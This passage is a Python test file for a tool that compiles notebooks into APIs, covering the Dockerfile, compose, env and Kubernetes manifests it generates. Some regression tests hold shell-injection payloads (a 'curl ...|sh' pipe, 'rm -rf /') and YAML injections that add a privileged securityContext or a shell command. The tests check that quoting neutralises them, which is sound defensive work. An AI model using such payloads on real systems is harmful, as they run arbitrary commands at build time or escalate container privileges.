    assert "rm -rf /var/lib/apt/lists/*" in content


def test_apt_install_content_preserves_a_version_pin_unquoted():
    """A real, valid apt version pin (containing "=", "+", "."; no shell
    metacharacters) needs no quoting at all -- shlex.quote leaves it
    completely unchanged, the identical byte-for-byte output this
    function already produced before the shlex.quote fix existed.
    """

    content = apt_install_content(["libpq-dev=13.11-0+deb12u1"])

    assert "libpq-dev=13.11-0+deb12u1 \\" in content
    assert "'" not in content


def test_apt_install_content_neutralizes_a_shell_injection_attempt():
    """Confirmed exploitable before this fix: _extract_explicit_apt_
    packages (backend/compiler.py) matches an "apt-requires" directive's
    own package token against `\\S+` -- any non-whitespace text, not
    validated as a plausible apt package/version-pin token -- and this
    function's own bare (non-JSON-array) `RUN` instruction executes via
    `/bin/sh -c` at real `docker build` time. A value of
    "libpq-dev; curl http://x/y|sh #" produced a RUN line `docker build`
    executed as three real shell commands: install libpq-dev, pipe a
    remote script straight into `sh`, then comment out the rest of the
    line (silently dropping the trailing `rm -rf /var/lib/apt/lists/*`
    too) -- arbitrary command execution during the build, not merely an
    unusual package name.
    """

    import shlex as shlex_module

    malicious = "libpq-dev; curl http://x/y|sh #"

    content = apt_install_content([malicious])

    # Parsed back with shlex (the real shell's own tokenizing rules), the
    # malicious value survives as exactly one token -- apt-get can only
    # ever see it as one (invalid, cleanly failing) package name, never
    # as shell syntax with its own "curl"/"sh"/"#".
    run_line = content.splitlines()[1].rstrip(" \\")
    assert shlex_module.split(run_line) == [malicious]
    # The trailing cleanup command must still be intact, not swallowed
    # by the injected "#" comment the way it was before this fix.
    assert content.count("&& rm -rf /var/lib/apt/lists/*") == 1


def test_apt_install_content_escapes_an_embedded_single_quote():
    """A value containing its own literal single quote must not be able
    to close shlex.quote's own added quoting early. Verified by actually
    parsing the rendered line back with shlex (the real shell's own
    tokenizing rules) and confirming the malicious value survives as
    exactly one token, byte-for-byte -- not by pattern-matching the
    escaped text, which shlex.quote is free to spell differently across
    Python versions.
    """
    import shlex as shlex_module

    malicious = "libpq-dev'; rm -rf /; echo '"

    content = apt_install_content([malicious])

    run_line = content.splitlines()[1].rstrip(" \\")
    assert shlex_module.split(run_line) == [malicious]


def test_dockerfile_content_omits_apt_block_by_default():
    """The overwhelming majority of notebooks use no "apt-requires"
    directive at all -- the generated Dockerfile for one of them must be
    byte-for-byte identical to what dockerfile_content already produced
    before this parameter existed.
    """

    without_param = dockerfile_content("generated", "3.12")
    with_empty_list = dockerfile_content("generated", "3.12", apt_packages=[])
    with_none = dockerfile_content("generated", "3.12", apt_packages=None)

    assert without_param == with_empty_list == with_none
    assert "apt-get" not in without_param


def test_dockerfile_content_includes_apt_block_before_pip_install():
    """A system library needed to *build* a pip package (not merely to
    run it) must already be present before `pip install` runs, or the
    build itself fails with nothing installed yet to fix it.
    """

    content = dockerfile_content("generated", "3.12", apt_packages=["libpq-dev"])

    assert "libpq-dev" in content
    assert content.index("apt-get install") < content.index("pip install")


def test_dockerfile_content_apt_block_matches_apt_install_content():

    apt_packages = ["libpq-dev", "gcc"]

    full_dockerfile = dockerfile_content("generated", "3.12", apt_packages)

    assert apt_install_content(apt_packages) in full_dockerfile


def test_generate_dockerfile_writes_the_apt_block_when_given_packages(tmp_path):

    output_path = tmp_path / "Dockerfile"

    generate_dockerfile(
        str(output_path), "generated", python_version="3.12",
        apt_packages=["libpq-dev"],
    )

    content = output_path.read_text(encoding="utf-8")
    assert "apt-get install -y --no-install-recommends" in content
    assert "libpq-dev" in content


def test_compiler_pipeline_dockerfile_base_image_matches_the_compiling_interpreter(
    tmp_path, monkeypatch
):
    """Confirmed broken before this fix: the Dockerfile always hardcoded
    "FROM python:3.11-slim" regardless of what interpreter actually ran
    the compile -- while requirements.txt's versions (_pinned_requirement)
    are pinned against exactly that interpreter's installed packages. A
    pinned package whose wheels don't cover 3.11 (or that needs a newer
    Python) would silently break `docker build`'s
    `pip install -r requirements.txt` for anyone compiling on a different
    Python version, which this repository's own environment already is.
    """

    monkeypatch.setattr(
        "backend.compiler.compiling_python_version", lambda: "3.99"
    )

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    dockerfile = (output_dir / "Dockerfile").read_text(encoding="utf-8")

    assert "FROM python:3.99-slim" in dockerfile
    assert "FROM python:3.11-slim" not in dockerfile


def test_compiler_pipeline_generates_a_dockerignore_excluding_git_and_caches(tmp_path):
    """Confirmed exploitable before this fix: nothing wrote a
    .dockerignore alongside the Dockerfile, so `COPY . {package_name}/`
    picked up .git, __pycache__, local venvs, and notebooks from the
    build context into the image -- bloating it and, for .git, risking
    shipping history that was never meant to be in the image.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    dockerignore_path = output_dir / ".dockerignore"
    assert dockerignore_path.exists()

    dockerignore = dockerignore_path.read_text(encoding="utf-8")
    assert ".git/" in dockerignore
    assert "__pycache__/" in dockerignore
    assert ".venv/" in dockerignore


def test_generate_dockerignore_excludes_openapi_and_sdk_export_artifacts(tmp_path):
    """Confirmed exploitable before this fix: POST /api/export-openapi,
    POST /api/export-sdk, and the CLI's export-openapi/export-sdk
    commands all write openapi.json/openapi.yaml/sdk/ straight into the
    same output directory as the compiled app -- but the running app
    never reads any of them (it builds its OpenAPI schema live via
    custom_openapi(), not from a file on disk). Building/deploying any
    time after such an export baked these purely client-facing artifacts
    into the served image with no runtime benefit, the exact kind of
    build-context noise this .dockerignore already exists to keep out for
    .git/__pycache__/venvs/notebooks.
    """

    output_path = tmp_path / ".dockerignore"

    generate_dockerignore(str(output_path))

    dockerignore = output_path.read_text(encoding="utf-8")
    assert "openapi.json" in dockerignore
    assert "openapi.yaml" in dockerignore
    assert "sdk/" in dockerignore


def test_generate_dockerignore_excludes_compile_metadata(tmp_path):
    """.compile_metadata.json (write_compile_metadata, backend/compiler.py)
    is dashboard-internal bookkeeping written into the same output
    directory as the compiled app on every compile -- never read by the
    running app itself -- and its "source_notebook" field is the source
    notebook's absolute filesystem path on the compiling server. Before
    this fix, every `deploy`/`docker build` baked that server-side path
    straight into the shipped image, the exact class of build-context leak
    this .dockerignore already exists to prevent for openapi.json/
    openapi.yaml/sdk/.
    """

    output_path = tmp_path / ".dockerignore"

    generate_dockerignore(str(output_path))

    dockerignore = output_path.read_text(encoding="utf-8")
    assert ".compile_metadata.json" in dockerignore


def test_generate_dockerignore_excludes_docker_compose(tmp_path):
    """docker-compose.yml (generate_docker_compose, backend/generator/
    docker_generator.py) is now written into the same output directory
    as the compiled app on every compile too -- a purely local-dev/
    deploy-tooling convenience file the running app never reads at
    runtime, the identical "never read by the app, so it shouldn't ship
    in the image" reasoning this .dockerignore already applies to
    openapi.json/openapi.yaml/sdk/.
    """

    output_path = tmp_path / ".dockerignore"

    generate_dockerignore(str(output_path))

    dockerignore = output_path.read_text(encoding="utf-8")
    assert "docker-compose.yml" in dockerignore


def test_generate_dockerignore_excludes_readme(tmp_path):
    """README.md (generate_readme, backend/generator/docker_generator.py)
    is purely documentation for a human looking at the compiled output
    directory or a downloaded bundle -- never read by the running app
    itself, the identical reasoning this .dockerignore already applies to
    .env.example/docker-compose.yml.
    """

    output_path = tmp_path / ".dockerignore"

    generate_dockerignore(str(output_path))

    dockerignore = output_path.read_text(encoding="utf-8")
    assert "README.md" in dockerignore


def test_docker_compose_content_matches_generate_docker_composes_own_output(tmp_path):
    """docker_compose_content is the pure string generate_docker_compose
    itself writes to disk -- see dockerfile_content's own docstring for
    why this split exists. Confirms the two can't drift apart, the same
    "preview matches the real write" guarantee already covered for
    dockerfile_content/generate_dockerfile above.
    """

    env_vars = [
        {"name": "NOTEBOOK_API_KEY", "default": "dev-key", "description": "..."},
    ]

    output_path = tmp_path / "docker-compose.yml"

    generate_docker_compose(str(output_path), "myapp", env_vars)

    assert (
        output_path.read_text(encoding="utf-8")
        == docker_compose_content("myapp", env_vars)
    )


def test_docker_compose_content_uses_the_given_package_name_as_the_service_name():

    content = docker_compose_content("myapp", [])

    assert "services:" in content
    assert "  myapp:" in content
    assert "    build: ." in content


def test_docker_compose_content_sets_an_unless_stopped_restart_policy():
    """Compose's own default restart policy is "no" -- without this, a
    container that crashed or was OOM-killed just stayed down until an
    operator noticed and re-ran `docker compose up` by hand, defeating
    the whole point of a `docker compose up -d`-style unattended
    deployment.
    """

    content = docker_compose_content("generated", [])

    assert "    restart: unless-stopped\n" in content


def test_docker_compose_content_maps_port_on_both_sides_via_the_port_env_var():
    """The Dockerfile's own CMD/HEALTHCHECK bind/probe whatever $PORT is
    set to at container start (see dockerfile_content above) -- the
    compose file's own port mapping must track the exact same variable
    on *both* sides (host and container), or a caller overriding $PORT
    would map traffic to a container port the app never actually bound
    to.
    """

    content = docker_compose_content("generated", [])

    assert ":${PORT:-8000}:${PORT:-8000}\"" in content
    assert "PORT=${PORT:-8000}" in content


def test_docker_compose_content_lists_every_env_var_with_its_own_default():

    env_vars = [
        {"name": "NOTEBOOK_API_KEY", "default": "dev-key", "description": "..."},
        {"name": "NOTEBOOK_API_MAX_TASKS", "default": "10000", "description": "..."},
    ]

    content = docker_compose_content("generated", env_vars)

    assert "NOTEBOOK_API_KEY=${NOTEBOOK_API_KEY:?set NOTEBOOK_API_KEY in .env or your shell, for example from openssl rand -hex 32}" in content
    assert "NOTEBOOK_API_MAX_TASKS=${NOTEBOOK_API_MAX_TASKS:-10000}" in content


def test_docker_compose_content_with_no_env_vars_still_maps_port():
    """An empty env_vars list (or None) must still produce a valid,
    usable compose file -- just with nothing beyond PORT in its own
    "environment:" section -- rather than a malformed file missing the
    "environment:" key's own required list entirely.
    """

    content = docker_compose_content("generated", [])

    assert "environment:\n      - PORT=${PORT:-8000}\n" in content

    content_none = docker_compose_content("generated", None)

    assert content_none == content


def test_generate_dockerignore_excludes_env_example(tmp_path):
    """.env.example (generate_env_example, backend/generator/
    docker_generator.py) is now written into the same output directory
    as the compiled app on every compile too -- a template for an
    operator to copy to their own .env, never read by the running app
    itself, the identical "never read by the app, so it shouldn't ship
    in the image" reasoning this .dockerignore already applies to
    Dockerfile/.dockerignore/docker-compose.yml.
    """

    output_path = tmp_path / ".dockerignore"

    generate_dockerignore(str(output_path))

    dockerignore = output_path.read_text(encoding="utf-8")
    assert ".env.example" in dockerignore


def test_env_example_content_matches_generate_env_examples_own_output(tmp_path):
    """env_example_content is the pure string generate_env_example itself
    writes to disk -- see dockerfile_content's own docstring for why this
    split exists. Confirms the two can't drift apart, the same "preview
    matches the real write" guarantee already covered for
    dockerfile_content/generate_dockerfile above.
    """

    env_vars = [
        {"name": "NOTEBOOK_API_KEY", "default": "dev-key", "description": "A key."},
    ]

    output_path = tmp_path / ".env.example"

    generate_env_example(str(output_path), env_vars)

    assert (
        output_path.read_text(encoding="utf-8")
        == env_example_content(env_vars)
    )


def test_env_example_content_lists_every_env_var_with_its_own_default_and_description():

    env_vars = [
        {
            "name": "NOTEBOOK_API_KEY", "default": "dev-key",
            "description": "The API key clients must present.",
        },
        {
            "name": "NOTEBOOK_API_MAX_TASKS", "default": "10000",
            "description": "Maximum pending background tasks.",
        },
    ]

    content = env_example_content(env_vars)

    assert "\n# NOTEBOOK_API_KEY=\n" in content
    assert "dev-key" not in content
    assert "# The API key clients must present." in content
    assert "NOTEBOOK_API_MAX_TASKS=10000" in content
    assert "# Maximum pending background tasks." in content


def test_env_example_content_always_includes_port():
    """PORT is deliberately excluded from GENERATED_APP_ENV_VARS itself
    (it's read by the Dockerfile's own CMD/HEALTHCHECK and docker-
    compose.yml's own "ports" mapping, never by the compiled app) --
    but docker_compose_content already includes it unconditionally in
    its own "environment:" section, and this must too, for the same
    reason: an operator commonly wants to override the host-side port
    without touching the generated docker-compose.yml itself.
    """

    content = env_example_content([])

    assert "PORT=8000" in content


def test_env_example_content_with_no_env_vars_is_still_a_valid_file():

    content = env_example_content(None)

    assert "PORT=8000" in content
    assert content == env_example_content([])


def test_env_example_content_produces_a_value_that_can_actually_be_parsed_as_env_assignments():
    """Every non-comment, non-blank line must be a real NAME=value
    assignment -- the whole point is that `cp .env.example .env` alone
    already reproduces the compiled app's own unconfigured behavior.
    """

    env_vars = [
        {"name": "NOTEBOOK_API_KEY", "default": "dev-key", "description": "A key."},
        {"name": "NOTEBOOK_API_MAX_TASKS", "default": "10000", "description": "Cap."},
    ]

    content = env_example_content(env_vars)

    assignment_lines = [
        line for line in content.splitlines()
        if line and not line.startswith("#")
    ]

    assert assignment_lines == [
        "PORT=8000",
        "NOTEBOOK_API_MAX_TASKS=10000",
    ]
    assert "# NOTEBOOK_API_KEY=" in content


def test_compiler_pipeline_writes_apt_requires_directive_into_the_dockerfile(
    tmp_path
):
    """Confirmed missing before this feature: a notebook whose own
    dependency needs a system package present inside the image (e.g.
    `psycopg2` needing libpq-dev to build, or `opencv-python` needing
    libgl1 present at runtime) had exactly one path to a working image --
    hand-editing the generated Dockerfile after every single compile,
    since compile_notebook_to_api's own generate_dockerfile call never
    knew about anything beyond `pip install`.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: apt-requires libpq-dev\n"
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    dockerfile = (output_dir / "Dockerfile").read_text(encoding="utf-8")
    assert "apt-get install -y --no-install-recommends" in dockerfile
    assert "libpq-dev" in dockerfile
    assert dockerfile.index("apt-get install") < dockerfile.index("pip install")


def test_compiler_pipeline_omits_apt_block_for_a_notebook_with_no_directive(
    tmp_path
):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    dockerfile = (output_dir / "Dockerfile").read_text(encoding="utf-8")
    assert "apt-get" not in dockerfile


def test_compiler_pipeline_generates_a_docker_compose_file(tmp_path):
    """Confirmed missing before this feature: a compiled app had a
    Dockerfile but nothing to actually run it with beyond a hand-typed
    `docker run` -- POST /api/compile (and the CLI's own `compile`) now
    also writes a ready-to-use docker-compose.yml alongside it, on every
    compile, the same way the Dockerfile/.dockerignore already are.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    compose_path = output_dir / "docker-compose.yml"
    assert compose_path.is_file()

    compose = compose_path.read_text(encoding="utf-8")
    assert "services:\n  generated:\n    build: .\n" in compose
    assert "    restart: unless-stopped\n" in compose
    assert "NOTEBOOK_API_KEY=${NOTEBOOK_API_KEY:?set NOTEBOOK_API_KEY in .env or your shell, for example from openssl rand -hex 32}" in compose
    assert "NOTEBOOK_API_RATE_LIMIT_PER_MINUTE=${NOTEBOOK_API_RATE_LIMIT_PER_MINUTE:-0}" in compose


def test_compiler_pipeline_generates_an_env_example_file(tmp_path):
    """Confirmed missing before this feature: GET /api/env-vars-preview
    already answered "what env vars does a compiled app recognize" as
    structured JSON, but nothing ever actually wrote a ready-to-use
    .env.example an operator could `cp .env.example .env` from, unlike
    every other deployment artifact (Dockerfile, .dockerignore,
    docker-compose.yml) a compile already writes alongside app.py.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    env_example_path = output_dir / ".env.example"
    assert env_example_path.is_file()

    env_example = env_example_path.read_text(encoding="utf-8")
    assert "PORT=8000" in env_example
    assert "\n# NOTEBOOK_API_KEY=\n" in env_example
    assert "dev-key" not in env_example
    assert "NOTEBOOK_API_RATE_LIMIT_PER_MINUTE=0" in env_example


def test_generate_dockerignore_excludes_kubernetes_manifest(tmp_path):
    """kubernetes.yaml (generate_kubernetes_manifest, backend/generator/
    kubernetes_generator.py) is now written into the same output directory
    as the compiled app on every compile too -- a purely deploy-tooling
    convenience file the running app never reads at runtime, the identical
    "never read by the app, so it shouldn't ship in the image" reasoning
    this .dockerignore already applies to docker-compose.yml/.env.example.
    """

    output_path = tmp_path / ".dockerignore"

    generate_dockerignore(str(output_path))

    dockerignore = output_path.read_text(encoding="utf-8")
    assert "kubernetes.yaml" in dockerignore


def test_kubernetes_manifest_content_matches_generate_kubernetes_manifests_own_output(
    tmp_path
):
    """kubernetes_manifest_content is the pure string
    generate_kubernetes_manifest itself writes to disk -- see
    dockerfile_content's own docstring for why this split exists. Confirms
    the two can't drift apart, the same "preview matches the real write"
    guarantee already covered for dockerfile_content/generate_dockerfile
    above.
    """

    env_vars = [
        {"name": "NOTEBOOK_API_KEY", "default": "dev-key", "description": "..."},
    ]

    output_path = tmp_path / "kubernetes.yaml"

    generate_kubernetes_manifest(str(output_path), "myapp", env_vars)

    assert (
        output_path.read_text(encoding="utf-8")
        == kubernetes_manifest_content("myapp", env_vars)
    )


def test_kubernetes_manifest_content_uses_the_given_package_name_throughout():

    content = kubernetes_manifest_content("myapp", [])

    assert "  name: myapp\n" in content
    assert "    app: myapp\n" in content
    assert "image: myapp:unreleased\n" in content


def test_kubernetes_manifest_content_sanitizes_an_underscore_and_uppercase_package_name():
    """`package_name` only has to satisfy Python's own `isidentifier()`
    (package_name_for_output_dir, backend/compiler.py), which allows
    underscores and uppercase letters -- neither legal in a Kubernetes
    "metadata.name"/label value (lowercase alphanumeric or '-' only).
    Confirmed exploitable before this fix: `kubernetes_manifest_content`
    interpolated "My_Notebook_App" verbatim into "metadata: name:",
    producing a manifest `kubectl apply -f` rejects outright.
    """
    content = kubernetes_manifest_content("My_Notebook_App", [])

    assert "name: My_Notebook_App" not in content
    assert content.count("  name: my-notebook-app\n") == 3  # Deployment + Service + NetworkPolicy
    assert "    app: my-notebook-app\n" in content
    assert "      app: my-notebook-app\n" in content
    assert "        app: my-notebook-app\n" in content

    # The image *default* is separately lowercased (a later fix, since a
    # Docker image repository name must itself be all-lowercase) -- but
    # is otherwise still built straight from package_name, underscore(s)
    # and all: unlike a Kubernetes resource name, Docker's own naming
    # rule for a repository name allows underscores.
    assert "image: my_notebook_app:unreleased\n" in content


def test_kubernetes_manifest_content_falls_back_to_generated_for_an_all_underscore_name():
    content = kubernetes_manifest_content("___", [])

    assert "  name: generated\n" in content
    assert "    app: generated\n" in content


def test_kubernetes_manifest_content_truncates_a_package_name_over_63_characters():
    long_name = "a" * 80

    content = kubernetes_manifest_content(long_name, [])

    assert f"  name: {'a' * 63}\n" in content
    assert f"  name: {'a' * 64}\n" not in content


def test_kubernetes_manifest_content_renders_both_a_deployment_and_a_service():

    content = kubernetes_manifest_content("generated", [])

    documents = content.split("\n---\n")
    assert len(documents) == 3
    assert "kind: Deployment" in documents[0]
    assert "kind: Service" in documents[1]


def test_kubernetes_manifest_content_wires_up_health_and_readiness_probes():
    """GET /health and GET /ready are the compiled app's own two built-in
    routes with no Depends(verify_api_key) (see RESERVED_INFRASTRUCTURE_NAMES,
    backend/generator/api_generator.py) -- the same unauthenticated routes
    the Dockerfile's own HEALTHCHECK already curls, so a probe here needs
    no credential this manifest would otherwise have to embed.
    """

    content = kubernetes_manifest_content("generated", [])

    assert "livenessProbe:" in content
    assert "readinessProbe:" in content
    # /health backs both the liveness and the startup probe
    assert content.count("path: /health") == 2
    assert content.count("path: /ready") == 1


def test_kubernetes_manifest_content_drains_gracefully_on_rollout():
    """A preStop pause lets Service endpoint removal propagate before SIGTERM
    reaches uvicorn, and the grace period must outlast that pause."""

    content = kubernetes_manifest_content("generated", [])

    assert "preStop:" in content
    assert 'command: ["sleep", "5"]' in content
    grace = int(content.split("terminationGracePeriodSeconds:")[1].split()[0])
    assert grace > 5
    # pod-level setting sits under spec:, before the containers list
    assert content.index("terminationGracePeriodSeconds:") < content.index("containers:")


def test_kubernetes_manifest_content_adds_a_startup_probe_before_liveness():
    """A startupProbe holds off the liveness probe so a slow-loading notebook
    is not restarted while it boots."""

    content = kubernetes_manifest_content("generated", [])

    assert content.count("startupProbe:") == 1
    block = content.split("startupProbe:")[1].split("---")[0]
    assert "path: /health" in block
    failures = int(block.split("failureThreshold:")[1].split()[0])
    period = int(block.split("periodSeconds:")[1].split()[0])
    assert failures * period >= 120


def test_kubernetes_manifest_content_maps_container_port_to_the_port_env_var():

    content = kubernetes_manifest_content("generated", [])

    assert "containerPort: 8000" in content
    assert '- name: PORT\n              value: "8000"' in content


def test_kubernetes_manifest_content_lists_every_env_var_with_its_own_default():

    env_vars = [
        {"name": "NOTEBOOK_API_KEY", "default": "dev-key", "description": "..."},
        {"name": "NOTEBOOK_API_MAX_TASKS", "default": "10000", "description": "..."},
    ]

    content = kubernetes_manifest_content("generated", env_vars)

    # "dev-key" needs no YAML quoting (see _yaml_scalar,
    # backend/exporters/openapi_exporter.py); "10000" does, since an
    # unquoted "10000" would parse back as a YAML integer rather than the
    # string value a real container env var must always be.
    # NOTEBOOK_API_KEY is the one exception: a credential, so it is read from
    # a Secret rather than written out as a literal.
    assert 'value: dev-key' not in content
    assert (
        '- name: NOTEBOOK_API_KEY\n              valueFrom:\n'
        '                secretKeyRef:\n                  name: generated-secrets\n'
        '                  key: NOTEBOOK_API_KEY' in content
    )
    assert (
        '- name: NOTEBOOK_API_MAX_TASKS\n              value: "10000"' in content
    )


def test_kubernetes_manifest_content_with_no_env_vars_still_maps_port():
    """An empty env_vars list (or None) must still produce a valid,
    usable manifest -- just with nothing beyond PORT in its own "env:"
    list -- rather than a malformed file missing the "env:" key's own
    required list entirely.
    """

    content = kubernetes_manifest_content("generated", [])

    assert '- name: PORT\n              value: "8000"' in content

    content_none = kubernetes_manifest_content("generated", None)

    assert content_none == content


def test_kubernetes_manifest_content_defaults_image_to_package_name_latest():

    content = kubernetes_manifest_content("myapp", [])

    assert "image: myapp:unreleased\n" in content

    content_explicit_none = kubernetes_manifest_content("myapp", [], image=None)

    assert content_explicit_none == content


def test_kubernetes_manifest_content_lowercases_an_uppercase_package_name_in_the_default_image():
    """A Docker image repository name must itself be all-lowercase --
    confirmed exploitable before this fix: a compiled package named
    "MyNotebookApp" (a plain Python identifier, the only thing
    package_name_for_output_dir actually enforces) baked
    "MyNotebookApp:latest" into this manifest's own default "image:",
    a reference `docker build`/`docker pull` themselves reject outright.
    POST /api/deploy's own tag default already lowercases for exactly
    this reason -- this brings the plain-compile default (no explicit
    deploy) in line with it.
    """

    content = kubernetes_manifest_content("MyNotebookApp", [])

    assert "image: mynotebookapp:unreleased\n" in content
    assert "image: MyNotebookApp:unreleased\n" not in content

    # But a resource name/label value derived from the same package_name
    # is unaffected by this -- already lowercased (and sanitized) by
    # _k8s_resource_name regardless.
    assert "  name: mynotebookapp\n" in content


def test_kubernetes_manifest_content_does_not_lowercase_a_caller_supplied_image():
    """Only the *default* image (derived from package_name) is
    lowercased -- a caller-supplied "image" is used exactly as given,
    since it's an already-existing registry reference this function has
    no business rewriting.
    """

    content = kubernetes_manifest_content(
        "MyNotebookApp", [], image="Registry.Example.com/MyApp:v1"
    )

    assert "image: Registry.Example.com/MyApp:v1\n" in content


def test_kubernetes_manifest_content_respects_a_custom_image():
    """A real cluster can only ever pull an already-pushed image by its
    exact tag -- it can't `docker build` on an operator's behalf the way
    `docker compose up` effectively can. Before "image" existed, this
    manifest's own "image:" was always the hardcoded
    "{package_name}:latest", silently wrong the moment a caller actually
    deployed under any other tag.
    """

    content = kubernetes_manifest_content(
        "myapp", [], image="registry.example.com/myapp:v3"
    )

    assert "image: registry.example.com/myapp:v3\n" in content
    assert "image: myapp:latest" not in content


def test_kubernetes_manifest_content_quotes_an_image_containing_an_embedded_newline():
    """Confirmed exploitable before this fix: `image` was interpolated
    as a raw, unquoted f-string straight into a YAML value position, and
    `image` is caller-controlled byte-for-byte via POST /api/deploy's own
    "tag" (written here on every successful build) and GET
    /api/k8s-preview's own "image" query param. A "tag" containing an
    embedded newline followed by more YAML didn't just fail to parse --
    it successfully injected an entirely new, attacker-chosen key one
    indentation level below "image:", inside this exact container's own
    spec (reachable: securityContext, command, volumeMounts, ...).
    """

    malicious_image = (
        "myimage:latest\n"
        "          securityContext:\n"
        "            privileged: true"
    )

    content = kubernetes_manifest_content("myapp", [], image=malicious_image)

    # The entire malicious value is now a single quoted YAML scalar --
    # its embedded newlines survive only as an escaped "\n" inside the
    # quotes, never as a real line break that could start a new key.
    assert (
        'image: "myimage:latest\\n          securityContext:\\n'
        '            privileged: true"' in content
    )
    assert "\nsecurityContext:" not in content
    assert "          securityContext:\n            privileged: true\n" not in content


def test_kubernetes_manifest_content_escapes_a_double_quote_in_the_image():
    """A value containing its own literal double quote must not be able
    to close _yaml_scalar's own added quoting early.
    """

    content = kubernetes_manifest_content(
        "myapp", [], image='myimage:latest"\ncommand: ["sh"]'
    )

    assert '\\"' in content
    assert '\ncommand: ["sh"]\n' not in content


def test_kubernetes_manifest_content_quotes_a_numeric_looking_env_default():
    """An unquoted "10000" would parse back as a YAML integer, not the
    string value a real container env var must always be -- the same
    "numbers need quoting" rule GET /api/export-openapi's own YAML format
    already applies to every OpenAPI schema string.
    """

    content = kubernetes_manifest_content(
        "generated",
        [{"name": "NOTEBOOK_API_MAX_TASKS", "default": "10000"}],
    )

    assert '- name: NOTEBOOK_API_MAX_TASKS\n              value: "10000"' in content


def test_kubernetes_manifest_content_leaves_an_ordinary_env_default_unquoted():

    content = kubernetes_manifest_content(
        "generated",
        [{"name": "NOTEBOOK_API_ALLOWED_ORIGINS", "default": "example.com"}],
    )

    assert (
        "- name: NOTEBOOK_API_ALLOWED_ORIGINS\n              value: example.com"
        in content
    )


def test_generate_kubernetes_manifest_writes_the_given_image(tmp_path):

    output_path = tmp_path / "kubernetes.yaml"

    generate_kubernetes_manifest(
        str(output_path), "myapp", [], image="registry.example.com/myapp:v3"
    )

    assert (
        "image: registry.example.com/myapp:v3\n"
        in output_path.read_text(encoding="utf-8")
    )


def test_compiler_pipeline_generates_a_kubernetes_manifest_file(tmp_path):
    """Confirmed missing before this feature: a compiled app already got a
    Dockerfile, a docker-compose.yml for a single-host `docker compose up`,
    and a .env.example -- but nothing for a Kubernetes cluster, the
    deployment target GET /api/env-vars-preview's own docstring already
    names alongside docker-compose.yml/.env.example in passing. POST
    /api/compile (and the CLI's own `compile`) now also writes a
    ready-to-`kubectl apply` kubernetes.yaml alongside them, on every
    compile.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    manifest_path = output_dir / "kubernetes.yaml"
    assert manifest_path.is_file()

    manifest = manifest_path.read_text(encoding="utf-8")
    assert "  name: generated\n" in manifest
    # The key is read from a Secret, never baked in as the public default.
    assert "notebook-to-api-dev-key" not in manifest
    assert "secretKeyRef:" in manifest
    assert "NOTEBOOK_API_KEY" in manifest


def test_compiler_pipeline_generates_a_readme_file(tmp_path):
    """Confirmed missing before this feature: a compiled app shipped
    app.py, requirements.txt, a Dockerfile/.dockerignore/docker-
    compose.yml/.env.example, and optionally an OpenAPI export and SDK
    clients -- but nothing telling a human what any of it actually was.
    An operator who downloads GET /api/download's zip, or clones a deploy
    target's repo, had no single file saying which endpoints this
    specific compile exposes, that every one needs an X-API-Key header,
    or even the one command that actually runs the thing they just got.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def train_model(data: list) -> dict:\n    return {}\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    readme_path = output_dir / "README.md"
    assert readme_path.is_file()

    readme = readme_path.read_text(encoding="utf-8")
    assert readme.startswith("# generated")
    assert "`POST /add`" in readme
    assert (
        "`POST /train_model` -- enqueues a background task" in readme
    )
    assert "X-API-Key" in readme
    assert "docker compose up --build" in readme
    assert "NOTEBOOK_API_KEY" in readme
    # The README's local-run block ends in the parent directory, but
    # docker-compose.yml lives inside the output folder: the Docker step must
